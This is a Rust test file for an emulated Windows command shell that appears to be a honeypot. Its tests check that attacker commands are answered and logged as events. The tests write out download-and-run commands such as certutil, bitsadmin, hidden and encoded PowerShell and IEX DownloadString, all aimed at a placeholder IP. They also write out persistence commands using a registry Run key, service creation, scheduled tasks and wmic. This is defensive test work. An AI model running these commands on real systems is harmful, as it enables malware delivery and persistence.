        b"cd C:\\Data\rcopy servers.csv notes.txt\rn\rtype notes.txt\rcopy servers.csv notes.txt\ry\rtype notes.txt\rexit\r",
    )
    .await;
    assert_eq!(t.matches("(Yes/No/All): ").count(), 2, "{t:?}");
    let (before, after) = t.split_at(t.rfind("copy servers.csv").expect("second"));
    assert!(before.contains("alpha 1"), "{t:?}");
    assert!(after.contains("sql01"), "{t:?}");
    let mut c = Cmd::new();
    c.run(r"cd C:\Data").await;
    c.batch("r.bat", &["@copy servers.csv notes.txt"]).await;
    assert_eq!(c.out("r").await, "        1 file(s) copied.\n");
}

/// Answers every URL but those containing `missing`, and keeps what was asked.
#[derive(Debug, Default)]
struct Recorded(Mutex<Vec<(String, String)>>);

impl FetchHook for Recorded {
    fn fetch<'a>(&'a self, req: &'a FetchRequest) -> BoxFuture<'a, FetchOutcome> {
        self.0
            .lock()
            .expect("lock")
            .push((req.tool.clone(), req.url.clone()));
        let answer = if req.url.contains("missing") {
            FetchOutcome::HttpError {
                status: 404,
                reason: "Not Found".into(),
            }
        } else {
            FetchOutcome::Fetched {
                status: 200,
                content_type: Some("application/octet-stream".into()),
                body: b"MZpayload".to_vec(),
            }
        };
        Box::pin(async move { answer })
    }
}

fn fetching() -> (Cmd, Arc<Recorded>) {
    let fetch = Arc::new(Recorded::default());
    let (mut hooks, obs) = hooks();
    hooks.fetch = fetch.clone();
    let s = ShellSession::cmd(
        dialect(),
        persona(),
        Box::new(windows_fs()),
        params(hooks),
        line_mode(),
    )
    .expect("cmd session");
    (Cmd { s, obs }, fetch)
}

#[tokio::test]
async fn download_commands_report_their_url_and_keep_what_the_hook_returns() {
    let (mut c, fetch) = fetching();
    c.run(r"cd C:\Windows\Temp").await;
    c.check(&[
        (
            "certutil.exe -urlcache -split -f http://192.0.2.1/a.exe a.exe",
            "****  Online  ****\nCertUtil: command completed (illustrative).\n",
        ),
        ("certutil -urlcache -f https://192.0.2.1/dir/b.bin >nul", ""),
        ("dir /b", "a.exe\nb.bin\n"),
        (
            "certutil -urlcache -f http://192.0.2.1/missing.exe m.exe",
            "****  Online  ****\nCertUtil: download failed: http_error 404\n",
        ),
        (
            "bitsadmin /transfer j /download /priority high http://192.0.2.1/c.exe C:\\Windows\\Temp\\c.exe",
            "Transfer complete.\n",
        ),
        (
            "powershell -nop -w hidden -c \"(New-Object Net.WebClient).DownloadFile('http://192.0.2.1/d.exe','d.exe')\"",
            "",
        ),
        (
            "powershell -ExecutionPolicy Bypass Invoke-WebRequest -Uri http://192.0.2.1/e.exe -OutFile e.exe",
            "",
        ),
        (
            "powershell IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.1/f.ps1')",
            "",
        ),
        ("dir /b", "a.exe\nb.bin\nc.exe\nd.exe\ne.exe\n"),
    ])
    .await;
    // `-EncodedCommand`: UTF-16LE, Base64.
    let script = "iwr http://192.0.2.1/g.exe -o g.exe";
    let utf16: Vec<u8> = script.encode_utf16().flat_map(u16::to_le_bytes).collect();
    let encoded = base64::engine::general_purpose::STANDARD.encode(utf16);
    assert_eq!(c.run(&format!("powershell -enc {encoded}")).await.1, 0);
    let asked = fetch.0.lock().expect("lock").clone();
    let tools: Vec<&str> = asked.iter().map(|(t, _)| t.as_str()).collect();
    assert_eq!(
        tools,
        [
            "certutil",
            "certutil",
            "certutil",
            "bitsadmin",
            "powershell",
            "powershell",
            "powershell",
            "powershell"
        ]
    );
    assert_eq!(asked.last().expect("asked").1, "http://192.0.2.1/g.exe");
    let events = c.obs.events();
    let saved = events
        .iter()
        .filter(|e| {
            matches!(
                e,
                ShellEvent::DownloadAttempt {
                    saved_as: Some(_),
                    ..
                }
            )
        })
        .count();
    assert_eq!(saved, 6);
    assert!(events.iter().any(|e| matches!(
        e,
        ShellEvent::ExecutionAttempt { argv, .. } if argv.last().is_some_and(|a| a == script)
    )));
    // A downloaded program that is run is an execution attempt, nothing more.
    assert_eq!(c.run("g.exe").await, (String::new(), 0));
}

#[tokio::test]
async fn certutil_encodes_decodes_and_hashes() {
    let mut c = Cmd::new();
    c.check(&[
        (r"cd C:\Data", ""),
        (
            "certutil -encode notes.txt n.b64",
            "Input Length = 26\nOutput Length = 96\n",
        ),
        ("certutil -decode n.b64 n.txt >nul", ""),
        ("type n.txt", "alpha 1\nbeta 2\nGamma 3\n"),
        (
            "certutil -decode n.b64 n.txt",
            "CertUtil: C:\\Data\\n.txt exists (illustrative).\n",
        ),
        ("echo !!!>bad.b64", ""),
        (
            "certutil -decode bad.b64 bad.bin",
            "CertUtil: the input is not valid (illustrative).\n",
        ),
    ])
    .await;
    let out = c.out("certutil -hashfile notes.txt SHA256").await;
    assert!(out.starts_with("SHA256 hash of notes.txt:\n"), "{out:?}");
    // Without a download there is nothing to emulate: a miss.
    assert_eq!(c.out("powershell -c Get-Process").await, "");
    assert!(
        c.obs
            .events()
            .iter()
            .any(|e| matches!(e, ShellEvent::Miss { .. }))
    );
}

#[tokio::test]
async fn tab_cycles_through_file_names() {
    // `dir /b C:\Data\` then Tab twice: the second name; Tab after `cd` offers directories.
    let (t, _) =
        typed(b"cd C:\\Data\rtype n\t\rtype \t\t\rcd C:\\pro\t\rcd\rtype nosuch\t\rexit\r").await;
    assert!(t.contains("alpha 1"), "{t:?}");
    assert!(t.contains("sql01"), "{t:?}");
    assert!(t.contains("C:\\Program Files>"), "{t:?}");
}

#[tokio::test]
async fn only_the_first_bytes_of_a_long_batch_file_are_run() {
    let mut c = Cmd::with_limits(Limits {
        max_batch_bytes: 40,
        ..Limits::default()
    });
    c.run(r"cd C:\Data").await;
    let padding = format!("rem {}", "x".repeat(60));
    c.batch(
        "long.bat",
        &["@echo off", "echo first", &padding, "echo second"],
    )
    .await;
    c.check(&[("long.bat", "first\n")]).await;
    assert!(
        c.obs
            .events()
            .iter()
            .any(|e| matches!(e, ShellEvent::Anomaly { kind, .. } if kind == "batch_truncated"))
    );
}

#[tokio::test]
async fn a_batch_file_that_calls_itself_stops_at_the_call_depth() {
    let mut c = Cmd::with_limits(Limits {
        max_call_depth: 5,
        ..Limits::default()
    });
    c.run(r"cd C:\Data").await;
    c.batch("r.bat", &["@echo off", "set /a N+=1", "call r.bat"])
        .await;
    c.run("set N=0").await;
    c.run("r.bat").await;
    assert_eq!(c.out("echo %N%").await, "5\n");
}

#[tokio::test]
async fn the_dialect_names_the_extensions_when_pathext_is_unset() {
    let mut c = Cmd::new();
    c.run(r"cd C:\Data").await;
    c.batch("here.cmd", &["@echo found"]).await;
    c.run("set PATHEXT=").await;
    assert_eq!(c.out("here").await, "found\n");
}

/// `&&` and `||` look at how the command just run ended, not at ERRORLEVEL, which commands
/// such as `echo` leave as they find it.
#[tokio::test]
async fn conditional_operators_test_the_command_just_run() {
    let mut c = Cmd::new();
    c.run("cmd /c exit 3").await;
    c.check(&[
        // The space before the operator is part of what `echo` prints.
        ("echo b && echo c", "b \nc\n"),
        ("echo b || echo c", "b \n"),
        ("echo %errorlevel%", "3\n"),
        ("cmd /c exit 1 || echo failed", "failed\n"),
        ("cmd /c exit 0 && echo fine", "fine\n"),
        ("(if 1==0 echo x) && echo ran", "ran\n"),
        ("(if 1==1 cmd /c exit 2) && echo not || echo yes", "yes\n"),
    ])
    .await;
}

#[tokio::test]
async fn copy_joins_files_byte_for_byte() {
    let mut c = Cmd::new();
    c.run(r"cd C:\Windows\Temp").await;
    c.run("echo one>a.bin").await;
    c.run("echo two>b.bin").await;
    c.check(&[
        (
            "copy /b a.bin+b.bin joined.bin",
            "C:\\Windows\\Temp\\a.bin\nC:\\Windows\\Temp\\b.bin\n        1 file(s) copied.\n",
        ),
        ("type joined.bin", "one\ntwo\n"),
        (
            "copy /b joined.bin + a.bin",
            "C:\\Windows\\Temp\\joined.bin\nC:\\Windows\\Temp\\a.bin\n        1 file(s) copied.\n",
        ),
        ("type joined.bin", "one\ntwo\none\n"),
        (
            "copy /b a.bin+nothing.bin other.bin",
            "C:\\Windows\\Temp\\a.bin\nThe system cannot find the file specified.\n",
        ),
        ("if exist other.bin echo yes", ""),
    ])
    .await;
}

#[tokio::test]
async fn del_and_findstr_search_below_a_directory() {
    let mut c = Cmd::new();
    c.run(r"cd C:\Windows\Temp").await;
    c.run("mkdir tree\\sub").await;
    c.run("echo needle one>tree\\top.log").await;
    c.run("echo needle two>tree\\sub\\low.log").await;
    c.run("echo other>tree\\sub\\keep.txt").await;
    c.check(&[
        (
            "findstr /s needle *.log",
            "tree\\top.log:needle one\ntree\\sub\\low.log:needle two\n",
        ),
        (
            "findstr /s /m needle tree\\*",
            "C:\\Windows\\Temp\\tree\\top.log\nC:\\Windows\\Temp\\tree\\sub\\low.log\n",
        ),
    ])
    .await;
    let out = c.out("del /s /q tree\\*.log").await;
    assert_eq!(
        out,
        "Deleted file - C:\\Windows\\Temp\\tree\\top.log\n\
         Deleted file - C:\\Windows\\Temp\\tree\\sub\\low.log\n"
    );
    c.check(&[
        ("if exist tree\\top.log echo yes", ""),
        ("if exist tree\\sub\\keep.txt echo yes", "yes\n"),
    ])
    .await;
    let deleted = c
        .obs
        .events()
        .iter()
        .filter(|e| matches!(e, ShellEvent::FileDeleted { .. }))
        .count();
    assert_eq!(deleted, 2);
}

#[tokio::test]
async fn find_and_sort() {
    let mut c = Cmd::new();
    c.run(r"cd C:\Windows\Temp").await;
    c.run("echo beta>list.txt").await;
    c.run("echo Alpha>>list.txt").await;
    c.run("echo gamma \"q\">>list.txt").await;
    c.check(&[
        (
            "find \"a\" list.txt",
            "\n---------- LIST.TXT\nbeta\nAlpha\ngamma \"q\"\n",
        ),
        ("type list.txt | find \"alpha\"", ""),
        ("type list.txt | find /i \"alpha\"", "Alpha\n"),
        ("type list.txt | find /n /v \"a\"", ""),
        ("type list.txt | find /n \"m\"", "[3]gamma \"q\"\n"),
        ("type list.txt | find /c \"a\"", "3\n"),
        ("find /c \"zz\" list.txt", "\n---------- LIST.TXT: 0\n"),
        ("type list.txt | find \"\"\"q\"", "gamma \"q\"\n"),
        ("find a list.txt", "FIND: Parameter format not correct\n"),
        ("sort list.txt", "Alpha\nbeta\ngamma \"q\"\n"),
        ("type list.txt | sort /r", "gamma \"q\"\nbeta\nAlpha\n"),
        ("sort /+2 list.txt /o sorted.txt", ""),
        ("type sorted.txt", "gamma \"q\"\nbeta\nAlpha\n"),
    ])
    .await;
    assert_eq!(c.run("echo x| find \"y\"").await.1, 1);
    assert_eq!(c.run("echo x| find \"x\"").await.1, 0);
}

#[tokio::test]
async fn administration_tools_are_answered_and_recorded() {
    let mut c = Cmd::new();
    for line in [
        r#"reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v up /d C:\Temp\up.exe /f"#,
        r#"reg query HKLM\SOFTWARE\Nothing"#,
        r#"sc \\web01 create upd binPath= "C:\Temp\up.exe -s" start= auto"#,
        "sc query upd",
        r#"schtasks /Create /TN "Updater" /TR C:\Temp\up.exe /SC onlogon /F"#,
        r#"wmic process call create "C:\Temp\up.exe -x""#,
        "wmic /node:localhost os get caption",
    ] {
        let (out, status) = c.run(line).await;
        assert_eq!(status, 0, "{line}: {out}");
    }
    let changes: Vec<(String, String)> = c
        .obs
        .events()
        .iter()
        .filter_map(|e| match e {
            ShellEvent::ConfigChanged { path, op, .. } => Some((path.join(" "), op.clone())),
            _ => None,
        })
        .collect();
    let want = [
        (
            r"reg HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
            "add",
        ),
        ("sc upd", "create"),
        ("schtasks Updater", "create"),
        ("wmic process", "process_call_create"),
    ];
    assert_eq!(
        changes,
        want.map(|(p, o)| (p.to_owned(), o.to_owned())).to_vec()
    );
    let started: Vec<Vec<String>> = c
        .obs
        .events()
        .iter()
        .filter_map(|e| match e {
            ShellEvent::ExecutionAttempt { argv, .. } => Some(argv.clone()),
            _ => None,
        })
        .collect();
    assert_eq!(started, [vec![r"C:\Temp\up.exe -x".to_owned()]]);
    assert!(
        c.out("wmic os get caption")
            .await
            .contains("Illustrative Windows")
    );
    // Without a text for the action the answer is a miss, and the change is still recorded.
    c.run("sc delete upd").await;
    let events = c.obs.events();
    assert!(events.iter().any(|e| matches!(
        e,
        ShellEvent::ConfigChanged { op, .. } if op == "delete"
    )));
    assert!(events.iter().any(|e| matches!(e, ShellEvent::Miss { .. })));
}

#[tokio::test]
async fn findstr_reads_each_line_once() {
    let mut c = Cmd::new();
    // Many empty lines, as a file of line ends is.
    c.run(r"echo.> C:\Windows\Temp\n.txt").await;
    for _ in 0..16 {
        c.run(r"copy C:\Windows\Temp\n.txt+C:\Windows\Temp\n.txt C:\Windows\Temp\n.txt /y")
            .await;
    }
    let (out, status) = c
        .run(r#"findstr /v /c:"x" C:\Windows\Temp\n.txt | find /c /v """#)
        .await;
    assert_eq!(status, 0, "{out}");
    assert!(out.trim().ends_with("65536"), "{out:?}");
    // Every pattern may be tried on every line, and that is work.
    let many = "zz ".repeat(2000);
    let mut c2 = Cmd::with_limits(Limits {
        max_line_work: 200_000,
        ..Limits::default()
    });
    c2.run(r"echo abcdefghijklmnop> C:\Windows\Temp\a.txt")
        .await;
    for _ in 0..10 {
        c2.run(r"copy C:\Windows\Temp\a.txt+C:\Windows\Temp\a.txt C:\Windows\Temp\a.txt /y")
            .await;
    }
    c2.run(&format!(r#"findstr "{many}" C:\Windows\Temp\a.txt"#))
        .await;
    assert!(c2.s.ctx().meter.exhausted().is_some());
}
